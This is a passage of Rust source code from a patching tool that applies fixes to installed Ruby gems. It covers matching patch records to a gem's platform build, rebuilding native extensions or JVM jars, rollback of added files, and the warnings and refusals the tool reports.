/// ([`record_is_of_another_platform`]): `Some` for every such record.
/// The builds of one gem version pack the same Ruby and C sources, so
/// the one file a record is otherwise matched by does not tell them
/// apart, while a record written for a precompiled gem also lists that
/// gem's own binaries. The evidence named is the first file that shows
/// it, when there is one:
///
/// - it replaces a file the copy does not hold (an entry that fixes a
///   file's permissions alone does not count: the engine leaves it out
///   where the file is absent), or
/// - it brings compiled code (a shared library, a jar or a class file)
///   the copy does not hold as recorded: a replaced one with neither
///   side's content, an added one that is absent or has other content.
///   Compiled code is one build's alone, so even an added binary is not
///   written into another build's copy.
///
/// Other content in a file both builds hold (a Ruby file edited in
/// place, or one an earlier patch wrote) is not such a sign. A record of
/// another build that lists shared files alone is another build's all
/// the same, with no file named: what it attests (`?platform=`) is not
/// true of this copy.
///
/// A copy whose gemspec cannot say which build it is (no RubyGems
/// install, an unreadable gemspec, one that names another gem than its
/// dir) is not asked: it is matched as before.
pub async fn another_builds_record<'f>(
    pkg_path: &Path,
    key: &str,
    files: &'f HashMap<String, PatchFileInfo>,
) -> Option<AnotherBuild<'f>> {
    let is_gem = crate::crawlers::types::Ecosystem::from_purl(key)
        == Some(crate::crawlers::types::Ecosystem::Gem);
    if !is_gem {
        return None;
    }
    let recorded = crate::utils::purl::gem_platform_qualifier(key)?;
    let copy = GemCopy::of(pkg_path)?;
    let spec_text = crate::utils::fs::read_regular_to_string(&copy.spec_path)
        .await
        .ok()?;
    let facts = SpecFacts::of(&spec_text, &copy.full_name);
    facts.release.as_ref()?;
    let installed = facts.platform.unwrap_or_else(|| "ruby".to_string());
    if names_platform(key, &installed) {
        return None;
    }
    let mut names: Vec<&String> = files.keys().collect();
    names.sort();
    for name in names {
        let info = &files[name];
        let path = normalize_file_path(name);
        let compiled = is_library_name(leaf_of(path), None) || is_compiled_jvm_code(path);
        let verify = verify_file_patch(pkg_path, name, info).await;
        let absent = match verify.status {
            // The verifier says so of a file it could not read and of an
            // unsafe key as well: those are the engine's to report. So
            // is an entry that fixes the permissions alone of a file the
            // copy does not hold, which the engine leaves out.
            VerifyStatus::NotFound => {
                let missing = is_safe_relative_subpath(path)
                    && matches!(
                        tokio::fs::symlink_metadata(copy.gem_dir.join(path)).await,
                        Err(e) if e.kind() == std::io::ErrorKind::NotFound
                    );
                if !missing || info.is_permissions_only() {
                    continue;
                }
                true
            }
            // A file the record adds, which the verifier calls writable
            // whether it is there or not. One that holds the patch with
            // other permission bits is held as recorded.
            VerifyStatus::Ready
                if compiled && info.before_hash.is_empty() && !verify.permissions_only =>
            {
                verify.current_hash.is_none()
            }
            VerifyStatus::HashMismatch if compiled => false,
            _ => continue,
        };
        return Some(AnotherBuild {
            file: Some(name),
            absent,
            recorded: recorded.to_string(),
            installed,
        });
    }
    Some(AnotherBuild {
        file: None,
        absent: false,
        recorded: recorded.to_string(),
        installed,
    })
}

/// Whether the manifest record `key` was written for another platform's
/// gem than the copy at `pkg_path`: the record names a platform
/// (`?platform=x86_64-linux`), and the copy's gemspec says it is the
/// `ruby` platform's or a different platform's.
///
/// Such a record is never the copy's. The gems of one version share their
/// Ruby code and their sources, so the record's first file can match the
/// copy all the same, while its compiled files are another machine's:
/// applied, they are missing or hold other bytes, and the patch fails on
/// a copy the ruby-platform record patches. Every reader that picks
/// records for a copy asks this before it asks a file (`scan`, `apply`,
/// `apply --check`, `vex`, `rollback`). `rollback` still undoes one that
/// an earlier version wrote to such a copy: it tries every record of a
/// copy none of them matches, and takes one that left a file of its own
/// there
/// ([`other_platform_records_written`](crate::patch::apply::other_platform_records_written)).
///
/// `false` when the gemspec cannot say: a dir that is no RubyGems
/// install, or a copy whose gemspec is unreadable or names another gem
/// than its dir. The files decide for such a copy, as before.
pub async fn record_is_of_another_platform(pkg_path: &Path, key: &str) -> bool {
    use crate::crawlers::types::Ecosystem;
    if Ecosystem::from_purl(key) != Some(Ecosystem::Gem)
        || crate::utils::purl::gem_platform_qualifier(key).is_none()
    {
        return false;
    }
    let Some(copy) = GemCopy::of(pkg_path) else {
        return false;
    };
    let Ok(spec_text) = crate::utils::fs::read_regular_to_string(&copy.spec_path).await else {
        return false;
    };
    let facts = SpecFacts::of(&spec_text, &copy.full_name);
    if facts.release.is_none() {
        return false;
    }
    match facts.platform {
        None => true,
        Some(platform) => !names_platform(key, &platform),
    }
}

/// Whether the manifest record `key` (a purl) is the one written for gems
/// of `platform`: its `platform` qualifier names it. RubyGems spells the
/// glibc Linux platform with and without `-gnu`, by version; the two are
/// one platform.
fn names_platform(key: &str, platform: &str) -> bool {
    let plain = |p: &str| p.to_ascii_lowercase().trim_end_matches("-gnu").to_string();
    crate::utils::purl::purl_qualifier(key, "platform")
        .is_some_and(|named| plain(named) == plain(platform))
}

/// Whether the record `key` (a manifest purl) with `files` brings a
/// precompiled copy of `platform` its compiled code: it is the record
/// written for that platform ([`names_platform`]), and it replaces or adds
/// a shared library ([`is_library_name`]).
///
/// Such a record is the diff of the platform gem itself: the sources it
/// packs and the binaries built from them, one per Ruby minor the gem
/// supports. Applied whole it leaves the files of the patched platform
/// gem, which is what hosted mode installs. So nothing of it is a build
/// input here: a build of the source gem would replace the record's
/// binary for the Ruby that runs `apply` with a local one, and every
/// later check of that file would find neither content
/// (`apply --check`, `vex`, `rollback`).
///
/// A record for the copy's platform that changes a build input and brings
/// no library is not one: no binary in it was built from that input, so
/// the extension is rebuilt as it is for the ruby-platform record.
fn brings_own_build(platform: &str, key: &str, files: &HashMap<String, PatchFileInfo>) -> bool {
    names_platform(key, platform)
        && files.iter().any(|(file, info)| {
            !info.is_permissions_only() && is_library_name(leaf_of(normalize_file_path(file)), None)
        })
}

/// Whether the record `files` brings the gem at `gem_dir` a binary for
/// every Ruby it ships one for: each library of the record that is kept
/// per Ruby minor (`lib/a/3.4/a.so`) has every sibling the gem ships
/// ([`prebuilt_siblings`]) in the record too.
///
/// A record that leaves a Ruby's binary out is not applied as the copy's
/// own build ([`brings_own_build`]): that Ruby would go on loading the
/// unpatched code under a copy reported as patched. Its sources stay
/// build inputs, and the extension is built for the Ruby that runs
/// `apply`, as for any other record. So is one where what the gem ships
/// for other Rubies cannot be read ([`prebuilt_siblings_checked`]): an
/// unreadable dir is not a gem that ships no other Ruby.
fn covers_every_ruby(gem_dir: &Path, files: &HashMap<String, PatchFileInfo>) -> bool {
    let brought: std::collections::HashSet<&str> = files
        .iter()
        .filter(|(_, info)| !info.is_permissions_only())
        .map(|(file, _)| normalize_file_path(file))
        .filter(|rel| is_library_name(leaf_of(rel), None))
        .collect();
    brought.iter().all(|library| {
        prebuilt_siblings_checked(gem_dir, library).is_ok_and(|siblings| {
            siblings
                .iter()
                .all(|sibling| brought.contains(sibling.as_str()))
        })
    })
}

/// The files of the record `key` (a manifest purl) that can tell whether the
/// gem copy at `pkg_path` is the distribution the record was written for.
/// A release variant is matched to an installed copy by a file it replaces
/// ([`select_installed_variants`](crate::patch::apply::select_installed_variants)):
/// one that is missing means another distribution. That does not hold for a
/// build input of the ruby-platform record that an installed native gem
/// does not hold ([`files_as_installed`]): its absence says the copy was
/// built, not that it is another gem, and the source gem is where its
/// content is checked. Those files are left out.
///
/// On the JVM build of a gem (what JRuby installs) the ruby-platform
/// record is matched by the files that build takes of it
/// ([`installed_files`]): one the copy holds must hold the record's
/// content, and one it does not hold says nothing.
///
/// Any other record or copy: `files` as they are (a `java` record stays
/// unmatched on an MRI copy, and a record qualified for another platform
/// on a JRuby one).
pub async fn discriminating_files<'f>(
    pkg_path: &Path,
    key: &str,
    files: &'f HashMap<String, PatchFileInfo>,
) -> std::borrow::Cow<'f, HashMap<String, PatchFileInfo>> {
    use std::borrow::Cow;
    let is_gem = crate::crawlers::types::Ecosystem::from_purl(key)
        == Some(crate::crawlers::types::Ecosystem::Gem);
    if !is_gem || !is_ruby_platform_record(key) {
        return Cow::Borrowed(files);
    }
    let gem = InstalledGem::at(pkg_path).await;
    // The record as the copy takes it: for an MRI copy, `files` less the
    // permissions-only entries of files it does not hold.
    let taken = gem.record_files(key, files).await;
    if gem.jvm().is_some() {
        return taken;
    }
    let scope = gem.scope(key, &taken);
    let Some(copy) = gem.copy.filter(|_| !scope.inputs.is_empty()) else {
        return taken;
    };
    if !scope.builds_extensions && scope.precompiled.is_none() {
        return taken;
    }
    let (_, absent) = files_as_installed(&copy, &scope, &taken).await;
    if absent.is_empty() {
        return taken;
    }
    let mut telling = taken.into_owned();
    telling.retain(|key, _| !absent.iter().any(|path| path == normalize_file_path(key)));
    Cow::Owned(telling)
}

/// The record's files as `rollback` undoes them on the gem copy at
/// `pkg_path`. A build input `apply` added to a copy that did not hold it
/// ([`files_as_installed`]; the copy's backup lists them) is removed, not
/// restored to the content it has in the source gem. On the JVM build of a
/// gem, only the files `apply` wrote there for the record `key` (a manifest
/// purl) are undone ([`installed_files`]): one it skipped is not there to
/// restore. Any other copy: `files` as they are.
pub async fn rollback_files(
    pkg_path: &Path,
    key: &str,
    files: &HashMap<String, PatchFileInfo>,
) -> HashMap<String, PatchFileInfo> {
    let mut out = installed_files(pkg_path, key, files).await.into_owned();
    let Some(copy) = GemCopy::of(pkg_path) else {
        return out;
    };
    let info = crate::utils::fs::run_blocking(move || {
        let backup = copy.gem_dir.join(BACKUP_DIR);
        // A backup this tool made is a directory. A link there, or an
        // entry that cannot be told from one, is not read through.
        refuse_link(&backup, "a backup").ok()?;
        let bytes = read_regular_to_bytes_sync(&backup.join(BACKUP_INFO)).ok()?;
        serde_json::from_slice::<BackupInfo>(&bytes).ok()
    })
    .await;
    let Some(info) = info else {
        return out;
    };
    for (key, file) in out.iter_mut() {
        if info
            .absent_files
            .iter()
            .any(|path| path == normalize_file_path(key))
        {
            file.before_hash.clear();
        }
    }
    out
}

/// `name` of a `name-version[-platform]` dir, for the `gem pristine` hint:
/// the first `-` followed by a digit starts the version (gem names rarely
/// hold one).
fn gem_name_of(full_name: &str) -> &str {
    let bytes = full_name.as_bytes();
    (0..bytes.len())
        .find(|&i| bytes[i] == b'-' && bytes.get(i + 1).is_some_and(u8::is_ascii_digit))
        .map_or(full_name, |i| &full_name[..i])
}

/// The result of a copy in which nothing was verified and nothing written:
/// one that was refused (`error` says why), or one left as it was on
/// purpose (no `error`: it succeeded).
fn untouched_result(package_key: &str, pkg_path: &Path, error: Option<String>) -> ApplyResult {
    ApplyResult {
        package_key: package_key.to_string(),
        package_path: pkg_path.display().to_string(),
        success: error.is_none(),
        files_verified: Vec::new(),
        files_patched: Vec::new(),
        applied_via: HashMap::new(),
        error,
        sidecar: None,
        cause: None,
    }
}

fn refusal(package_key: &str, pkg_path: &Path, code: &'static str, detail: String) -> GemApplied {
    let mut result = untouched_result(package_key, pkg_path, Some(format!("{code}: {detail}")));
    result.cause = Some(crate::patch::apply::ApplyFailureCause::Coded(code));
    GemApplied {
        caveat: None,
        result,
        warning: Some((code.to_string(), detail)),
    }
}

fn list_inputs(scope: &NativeScope) -> String {
    let shown: Vec<&str> = scope
        .inputs
        .iter()
        .take(3)
        .map(|k| normalize_file_path(k))
        .collect();
    let more = scope.inputs.len().saturating_sub(shown.len());
    if more > 0 {
        format!("{} and {more} more", shown.join(", "))
    } else {
        shown.join(", ")
    }
}

/// [`apply_package_patch`] over a gem copy, with no warning of its own.
async fn plain_apply(
    read_scope: crate::utils::repo_root::ReadScope,
    package_key: &str,
    pkg_path: &Path,
    files: &HashMap<String, PatchFileInfo>,
    sources: &PatchSources<'_>,
    dry_run: bool,
    policy: MismatchPolicy,
) -> GemApplied {
    GemApplied {
        caveat: None,
        result: apply_package_patch(
            read_scope,
            package_key,
            pkg_path,
            files,
            sources,
            dry_run,
            policy,
        )
        .await,
        warning: None,
    }
}

/// The [`NOT_REBUILT_REASON`] warning of `--no-gem-native-rebuild`: the
/// record's sources (`inputs`) are written and what is compiled from them
/// is left to the caller, the extension of a gem or (`jars`) the jars of a
/// JVM gem. A `dry_run` writes nothing and says what `apply` would do.
fn opted_out_warning(
    package_key: &str,
    inputs: &str,
    jars: bool,
    dry_run: bool,
) -> (String, String) {
    let detail = match (jars, dry_run) {
        (false, false) => format!(
            "{package_key}: the patch changes native-extension sources ({inputs}), written \
             without rebuilding the extension (--no-gem-native-rebuild); Ruby loads the old \
             build until it is recompiled, and vex does not attest it"
        ),
        (false, true) => format!(
            "{package_key}: dry run: the patch changes native-extension sources ({inputs}); \
             apply would write them without rebuilding the extension \
             (--no-gem-native-rebuild), Ruby would load the old build until it is recompiled, \
             and vex would not attest it"
        ),
        (true, false) => format!(
            "{package_key}: the patch changes sources of the gem's jars ({inputs}), written \
             without rebuilding them (--no-gem-native-rebuild); JRuby loads the old jars until \
             they are rebuilt, and vex does not attest it"
        ),
        (true, true) => format!(
            "{package_key}: dry run: the patch changes sources of the gem's jars ({inputs}); \
             apply would write them without rebuilding the jars (--no-gem-native-rebuild), \
             JRuby would load the old jars until they are rebuilt, and vex would not attest it"
        ),
    };
    (NOT_REBUILT_REASON.to_string(), detail)
}

/// What is wrong with a copy that holds the record's files (or, on a
/// `dry_run`, would hold them once `apply` ran) while its compiled code
/// stays what it was, because `why`: the text of an incomplete patch
/// ([`GemCaveat::Incomplete`]). `inputs` names the record's sources that
/// are in no compiled code ([`list_inputs`]).
fn not_compiled_detail(inputs: &str, why: &str, dry_run: bool) -> String {
    if dry_run {
        format!(
            "dry run: apply would write the patch's files, but its native-extension sources \
             ({inputs}) would not be in the compiled code this install runs: {why}. That code \
             would stay as it was installed, only the patch's other files would be in effect, \
             and vex would not attest the patch"
        )
    } else {
        format!(
            "the patch's files were written, but its native-extension sources ({inputs}) are \
             not in the compiled code this install runs: {why}. That code is as it was \
             installed, only the patch's other files are in effect, and vex does not attest \
             the patch"
        )
    }
}

/// One gem copy's record, verified against the copy and about to be built.
struct Job<'a> {
    read_scope: crate::utils::repo_root::ReadScope,
    package_key: &'a str,
    pkg_path: &'a Path,
    /// The record's files.
    files: &'a HashMap<String, PatchFileInfo>,
    /// The record as the installed copy takes it
    /// ([`files_as_installed`]).
    installed_files: &'a HashMap<String, PatchFileInfo>,
    sources: &'a PatchSources<'a>,
    policy: MismatchPolicy,
    env: &'a RubyEnv,
    copy: &'a GemCopy,
    scope: &'a NativeScope,
    /// [`list_inputs`] of the scope, for the messages.
    inputs: &'a str,
}

impl Job<'_> {
    fn refuse(&self, code: &'static str, detail: String) -> GemApplied {
        refusal(self.package_key, self.pkg_path, code, detail)
    }

    /// The bytes each record file holds now, to put back if what follows
    /// fails.
    async fn originals(&self) -> Vec<(String, Option<Vec<u8>>)> {
        let keys: Vec<String> = self.files.keys().cloned().collect();
        let dir = self.pkg_path.to_path_buf();
        crate::utils::fs::run_blocking(move || {
            keys.into_iter()
                .filter(|k| is_safe_relative_subpath(normalize_file_path(k)))
                .map(|k| {
                    let bytes = read_regular_to_bytes_sync(&dir.join(normalize_file_path(&k))).ok();
                    (k, bytes)
                })
                .collect()
        })
        .await
    }

    /// Write the record's patched files into the installed copy. A write
    /// that fails is undone here: the result then lists nothing as patched.
    async fn write_sources(&self, originals: &[(String, Option<Vec<u8>>)]) -> ApplyResult {
        let mut result = apply_package_patch(
            self.read_scope,
            self.package_key,
            self.pkg_path,
            self.installed_files,
            self.sources,
            false,
            self.policy,
        )
        .await;
        if !result.success {
            revert_sources(self.pkg_path, originals, &result.files_patched).await;
            result.files_patched.clear();
            result.applied_via.clear();
        }
        result
    }

    /// The outcome of a copy whose sources are written and whose compiled
    /// code was built from them.
    fn built(&self, result: ApplyResult) -> GemApplied {
        let warning = result.files_patched.is_empty().then(|| {
            (
                REBUILT_CODE.to_string(),
                format!(
                    "{}: its native extension was rebuilt from sources that were already \
                     patched ({})",
                    self.package_key, self.inputs
                ),
            )
        });
        GemApplied {
            result,
            warning,
            caveat: None,
        }
    }

    /// The outcome of a copy that holds the record's files (`result` wrote
    /// them, or found them written) while its compiled code is what it
    /// was: a clean build showed that this install compiles nothing of the
    /// record (`why`). The patch is incomplete
    /// ([`GemCaveat::Incomplete`]), and nothing is put back. No marker is
    /// written, so `vex` and `apply --check` do not take the copy for
    /// patched ([`verify_native_build`]).
    fn not_compiled(&self, result: ApplyResult, why: &str) -> GemApplied {
        GemApplied::incomplete(
            result,
            self.package_key,
            not_compiled_detail(self.inputs, why, false),
        )
    }

    /// Write the record's files into a copy whose build showed that it
    /// compiles nothing of them (`why`), and report the patch as incomplete
    /// ([`not_compiled`](Self::not_compiled)): the patch's Ruby files take
    /// effect, and a file the gem compiles later on its own (one that
    /// builds its binary when it first runs) is the patched one (#2144).
    /// A record with a build input the copy does not hold (`absent`) is
    /// refused instead: only a build from the source gem accounts for a
    /// file added that way ([`files_as_installed`]).
    async fn write_without_build(&self, absent: &[String], why: &str) -> GemApplied {
        if !absent.is_empty() {
            return self.refuse(
                UNSUPPORTED_CODE,
                format!(
                    "the patch changes native-extension sources ({}), and they cannot take \
                     effect on this install: {why}; nothing was written.",
                    self.inputs
                ),
            );
        }
        let originals = self.originals().await;
        let result = self.write_sources(&originals).await;
        if !result.success {
            return GemApplied {
                result,
                warning: None,
                caveat: None,
            };
        }
        self.not_compiled(result, why)
    }

    /// The outcome of a copy that is as it was before the run, because
    /// `detail` (a [`BUILD_FAILED_CODE`] failure).
    async fn not_built(
        &self,
        mut result: ApplyResult,
        originals: &[(String, Option<Vec<u8>>)],
        detail: String,
    ) -> GemApplied {
        revert_sources(self.pkg_path, originals, &result.files_patched).await;
        result.success = false;
        result.cause = Some(crate::patch::apply::ApplyFailureCause::Coded(
            BUILD_FAILED_CODE,
        ));
        result.files_patched.clear();
        result.applied_via.clear();
        // What the written sources were advised about (`bundle install
        // --redownload` reverts them) is not true of a copy put back. It
        // still is of one an earlier run left a patched file in, which
        // this run did not write and so did not put back.
        let patched_before = result
            .files_verified
            .iter()
            .any(|v| v.status == crate::patch::apply::VerifyStatus::AlreadyPatched);
        if !patched_before {
            result.sidecar = None;
        }
        result.error = Some(format!("{BUILD_FAILED_CODE}: {detail}"));
        GemApplied {
            caveat: None,
            result,
            warning: Some((BUILD_FAILED_CODE.to_string(), detail)),
        }
    }
}

/// The remedy a refusal names for a gem RubyGems built at install time:
/// hosted mode installs the patched ruby-platform gem.
const HOSTED_HINT: &str = "Use `socket-patch scan --mode hosted`, which installs the patched gem \
                           through Bundler so RubyGems compiles it.";

/// Why the jars of a JVM gem are not a build of a record that changes what
/// they were built from ([`Job::not_compiled`]).
const JARS_NOT_REBUILT: &str = "the gem's jars were built from Java sources the patch changes, \
                                and they cannot be rebuilt here";

/// One record applied to the JVM build of a gem: the copy JRuby installs,
/// whose compiled code is jars. Nothing is built and no Ruby is started.
/// The files the copy takes of the record are written ([`jvm_record`]),
/// and that is the whole patch unless the record changes sources of the
/// gem's jars without bringing the compiled code
/// ([`jvm_unbuilt_inputs`]): the jars were built from those, so the copy's
/// compiled code is then not the patch's, and the patch is incomplete
/// ([`GemCaveat::Incomplete`]).
struct JvmApply<'a> {
    read_scope: crate::utils::repo_root::ReadScope,
    package_key: &'a str,
    pkg_path: &'a Path,
    sources: &'a PatchSources<'a>,
    dry_run: bool,
    policy: MismatchPolicy,
    env: &'a RubyEnv,
    copy: &'a GemCopy,
    /// The copy's platform (`java`).
    platform: &'a str,
    release: Option<GemId>,
}

impl JvmApply<'_> {
    /// The result of a copy this run verifies and writes nothing in.
    fn untouched(&self) -> ApplyResult {
        untouched_result(self.package_key, self.pkg_path, None)
    }

    async fn plain(&self, files: &HashMap<String, PatchFileInfo>) -> GemApplied {
        plain_apply(
            self.read_scope,
            self.package_key,
            self.pkg_path,
            files,
            self.sources,
            self.dry_run,
            self.policy,
        )
        .await
    }

    async fn apply(&self, files: &HashMap<String, PatchFileInfo>) -> GemApplied {
        let record = jvm_record(&self.copy.gem_dir, self.platform, self.package_key, files).await;
        let full_name = &self.copy.full_name;
        if record.jvm_inputs.is_empty() {
            // The code the record changes is not in this build at all.
            if record.files.is_empty() && !files.is_empty() {
                let detail = format!(
                    "none of the patch's files are part of the JRuby build of this gem \
                     ({full_name}): the code the patch changes is not in that build, so there \
                     is nothing to patch and nothing was written"
                );
                return GemApplied {
                    result: self.untouched(),
                    warning: None,
                    caveat: Some(GemCaveat::NotInBuild(detail)),
                };
            }
            return self.plain(&record.files).await;
        }

        // The record changes what the gem's jars were built from.
        let scope = NativeScope {
            inputs: record.jvm_inputs.clone(),
            builds_extensions: false,
            precompiled: Some(self.platform.to_string()),
            release: self.release.clone(),
        };
        let inputs = list_inputs(&scope);
        // Nothing of the record is in the copy to write, and its jars may
        // hold the code the patch fixes: incomplete, whoever compiles.
        if record.files.is_empty() {
            let detail = format!(
                "none of the patch's files are in the JRuby build of this gem ({full_name}) to \
                 write, and it changes sources of the gem's jars ({inputs}): \
                 {JARS_NOT_REBUILT}. Nothing was written, and vex does not attest the patch"
            );
            return GemApplied::incomplete(self.untouched(), self.package_key, detail);
        }
        // `--no-gem-native-rebuild`: the caller compiles what the patch
        // changes itself, so the files are written and the rest is the
        // caller's, as for an extension.
        if !self.env.rebuild {
            let mut applied = self.plain(&record.files).await;
            if applied.result.success {
                applied.warning = Some(opted_out_warning(
                    self.package_key,
                    &inputs,
                    true,
                    self.dry_run,
                ));
            }
            return applied;
        }
        // Files alone show what a real run comes to here, so a dry run
        // says the same: the record verifies, and the patch would be
        // incomplete.
        if self.dry_run {
            let verified = self.plain(&record.files).await;
            if !verified.result.success {
                return verified;
            }
            return GemApplied::incomplete(
                verified.result,
                self.package_key,
                not_compiled_detail(&inputs, JARS_NOT_REBUILT, true),
            );
        }
        let job = Job {
            read_scope: self.read_scope,
            package_key: self.package_key,
            pkg_path: self.pkg_path,
            files: &record.files,
            installed_files: &record.files,
            sources: self.sources,
            policy: self.policy,
            env: self.env,
            copy: self.copy,
            scope: &scope,
            inputs: &inputs,
        };
        job.write_without_build(&[], JARS_NOT_REBUILT).await
    }
}

/// [`apply_package_patch`] for one installed gem copy, rebuilding its
/// native extension when the record changes a build input (see the module
/// docs). A record without native inputs is applied exactly as
/// [`apply_package_patch`] applies it. The JVM build of a gem is never
/// rebuilt: it takes the record's files that are part of that build
/// ([`JvmApply`]). A JVM-platform gem that declares extensions is no such
/// build, and is rebuilt like any gem RubyGems built.
#[allow(clippy::too_many_arguments)]
pub async fn apply_gem_package_patch(
    read_scope: crate::utils::repo_root::ReadScope,
    package_key: &str,
    pkg_path: &Path,
    files: &HashMap<String, PatchFileInfo>,
    sources: &PatchSources<'_>,
    dry_run: bool,
    policy: MismatchPolicy,
    env: &RubyEnv,
    ruby_record: Option<RubyRecord<'_>>,
) -> GemApplied {
    let gem = InstalledGem::at(pkg_path).await;
    // A permissions-only entry of a file this copy does not hold has no bit
    // to clear: the copy takes the record without it.
    let taken = match &gem.copy {
        Some(copy) => {
            without_absent_permissions_only(&copy.gem_dir, std::borrow::Cow::Borrowed(files)).await
        }
        None => std::borrow::Cow::Borrowed(files),
    };
    let files = &*taken;
    // A record with a file mode this release cannot read goes to the file
    // engine, which refuses it before anything is written: no build is
    // started for it, and no part of it is applied to a JVM build. (Through
    // the one `plain_apply` call below: a second call site would put that
    // future in this function's poll frame a second time.)
    let unreadable_mode = crate::patch::apply::unreadable_mode_entry(files).is_some();
    // The JVM build of a gem has no extension to rebuild: the record is
    // applied as far as it concerns that build.
    if let Some((copy, platform)) = gem.jvm().filter(|_| !unreadable_mode) {
        let jvm = JvmApply {
            read_scope,
            package_key,
            pkg_path,
            sources,
            dry_run,
            policy,
            env,
            copy,
            platform,
            release: gem.facts.release.clone(),
        };
        return jvm.apply(files).await;
    }
    let scope = gem.scope(package_key, files);
    let own_build = gem.brings_own_build(package_key, files);
    let copy = gem.copy;
    // The record brings the copy's binaries: it is applied whole, after a
    // build an earlier release made over one of them is put back. (Boxed:
    // its own `plain_apply` calls stay out of this function's poll frame.)
    if let (true, false, Some(copy)) = (own_build, unreadable_mode, &copy) {
        let own = OwnBuildApply {
            read_scope,
            package_key,
            pkg_path,
            sources,
            dry_run,
            policy,
            copy,
            ruby_record,
        };
        return Box::pin(own.apply(files)).await;
    }
    if unreadable_mode || scope.inputs.is_empty() {
        return plain_apply(
            read_scope,
            package_key,
            pkg_path,
            files,
            sources,
            dry_run,
            policy,
        )
        .await;
    }
    let inputs = list_inputs(&scope);
    // A rebuild of this copy that an earlier run started and did not finish
    // (it was interrupted, or killed) left the previous build parked: the
    // copy is put back together before anything else, so what follows
    // sees a whole gem. A dry run changes nothing and reads the parked
    // build where it is.
    if let (false, Some(copy)) = (dry_run, &copy) {
        if let Err(e) = recover_interrupted_rebuild(copy).await {
            return refusal(
                package_key,
                pkg_path,
                UNSUPPORTED_CODE,
                format!(
                    "the patch changes native-extension sources ({inputs}), and {}; nothing \
                     was written",
                    recovery_refusal(copy, &e)
                ),
            );
        }
    }
    // `--no-gem-native-rebuild`: the caller compiles the extension itself
    // (the patches evaluation harness does), so the sources are written as
    // before #1996, and the warning says the build is the caller's.
    if !env.rebuild {
        let mut applied = plain_apply(
            read_scope,
            package_key,
            pkg_path,
            files,
            sources,
            dry_run,
            policy,
        )
        .await;
        if applied.result.success {
            applied.warning = Some(opted_out_warning(package_key, &inputs, false, dry_run));
        }
        return applied;
    }
    let Some(copy) = copy else {
        return refusal(
            package_key,
            pkg_path,
            UNSUPPORTED_CODE,
            format!(
                "the patch changes native-extension sources ({inputs}), but {} is not a \
                 RubyGems install with a specification to rebuild the extension from; \
                 nothing was written. {HOSTED_HINT}",
                pkg_path.display()
            ),
        );
    };
    if !scope.builds_extensions && scope.precompiled.is_none() {
        return refusal(
            package_key,
            pkg_path,
            UNSUPPORTED_CODE,
            format!(
                "the patch changes native-extension sources ({inputs}), but the installed gem \
                 builds no extension at install time and is not a precompiled platform gem, \
                 so nothing here compiles them and they cannot take effect; nothing was \
                 written."
            ),
        );
    }
    let precompiled = scope.precompiled.is_some();
    let (installed_files, absent) = files_as_installed(&copy, &scope, files).await;

    // Already patched and built from these sources: nothing to do, and no
    // Ruby is started. The one exception is a precompiled copy grafted for
    // one Ruby whose gem home another Ruby may share: `apply` under that
    // other Ruby grafts its binary too, and only the Ruby that runs can
    // say which it is. A dry run asks nothing.
    let built = {
        let (copy, scope, files) = (copy.clone(), scope.clone(), files.clone());
        crate::utils::fs::run_blocking(move || built_state(&copy, &scope, &files)).await
    };
    let unchanged = || {
        plain_apply(
            read_scope,
            package_key,
            pkg_path,
            &installed_files,
            sources,
            dry_run,
            policy,
        )
    };
    let grafted_for = match built {
        Built::Yes => return unchanged().await,
        Built::ForRubies(_) if dry_run => return unchanged().await,
        Built::ForRubies(minors) => Some(minors),
        Built::No => None,
    };

    // A gem RubyGems built can also be installed patched through hosted
    // mode; a precompiled one cannot (hosted mode refuses platform gems).
    let hint = if precompiled {
        String::new()
    } else {
        format!(" {HOSTED_HINT}")
    };
    let unbuildable = |why: String| {
        refusal(
            package_key,
            pkg_path,
            UNSUPPORTED_CODE,
            format!(
                "the patch changes native-extension sources ({inputs}), which only take \
                 effect once the extension is rebuilt, and it cannot be rebuilt here: \
                 {why}; nothing was written.{hint}"
            ),
        )
    };
    // What files alone tell: a build to replace and a Ruby to try.
    let preflight = match rebuild_preflight(&copy, env, precompiled).await {
        Ok(p) => p,
        // Built already, and no Ruby here to ask whether it is another's.
        Err(_) if grafted_for.is_some() => return unchanged().await,
        Err(why) => return unbuildable(why),
    };
    // A precompiled gem's extension can only be rebuilt from the source gem
    // of its version. Without that archive in the gem home's cache and
    // without the network, files alone tell there is no way to it.
    let gems = GemSource::of(&env.cwd, env.offline).await;
    let source = scope.source_gem();
    let needs_source_gem = |source: Option<&GemId>, why: String, missing: bool| {
        let archive = match source {
            Some(source) => format!("{}.gem", source.full_name()),
            None => "its ruby-platform gem".to_string(),
        };
        let remedy = match source {
            Some(source) if missing => format!(" {}", gems.remedy(&copy.home, source)),
            _ => String::new(),
        };
        refusal(
            package_key,
            pkg_path,
            UNSUPPORTED_CODE,
            format!(
                "the patch changes native-extension sources ({inputs}) of the precompiled gem \
                 {}, which only take effect once its extension is rebuilt from the source gem \
                 ({archive}), and that cannot be done here: {why}; nothing was written.{remedy}",
                copy.full_name
            ),
        )
    };
    let unnamed = || {
        format!(
            "{} does not name the gem and version it was installed from",
            copy.spec_path.display()
        )
    };
    if precompiled && grafted_for.is_none() {
        let Some(source) = &source else {
            return needs_source_gem(None, unnamed(), false);
        };
        if let Some(why) = gems.out_of_reach(&copy.home, source).await {
            return needs_source_gem(Some(source), why, true);
        }
    }

    // So can a gem RubyGems built, when the record changes an input its
    // build removed from the installed copy.
    if !precompiled && !absent.is_empty() {
        let out_of_reach = match &source {
            Some(source) => gems.out_of_reach(&copy.home, source).await,
            None => Some(unnamed()),
        };
        if let Some(why) = out_of_reach {
            let remedy = source.as_ref().map(|s| gems.remedy(&copy.home, s));
            return refusal(
                package_key,
                pkg_path,
                UNSUPPORTED_CODE,
                absent_inputs_detail(&inputs, &absent, &why, remedy.as_deref()),
            );
        }
    }

    // No program runs until the record's files verify against this copy:
    // until then nothing says the tree is the package the patch is for.
    // The pass writes nothing, and a dry run ends with it.
    let verified = apply_package_patch(
        read_scope,
        package_key,
        pkg_path,
        &installed_files,
        sources,
        true,
        policy,
    )
    .await;
    if !verified.success {
        return GemApplied {
            caveat: None,
            result: verified,
            warning: None,
        };
    }
    if dry_run {
        // The build is not one made from these sources (the marker check
        // above), so a real run rebuilds it: the warning says what `apply`
        // would still do (with every source already patched, where the
        // event reads `already_patched`, its `native_extension_rebuilt`).
        // Whether a Ruby here can build it is left to that run.
        let all_patched = !verified.files_verified.is_empty()
            && verified
                .files_verified
                .iter()
                .all(|v| v.status == crate::patch::apply::VerifyStatus::AlreadyPatched);
        let parked = !precompiled
            && preflight
                .installed
                .iter()
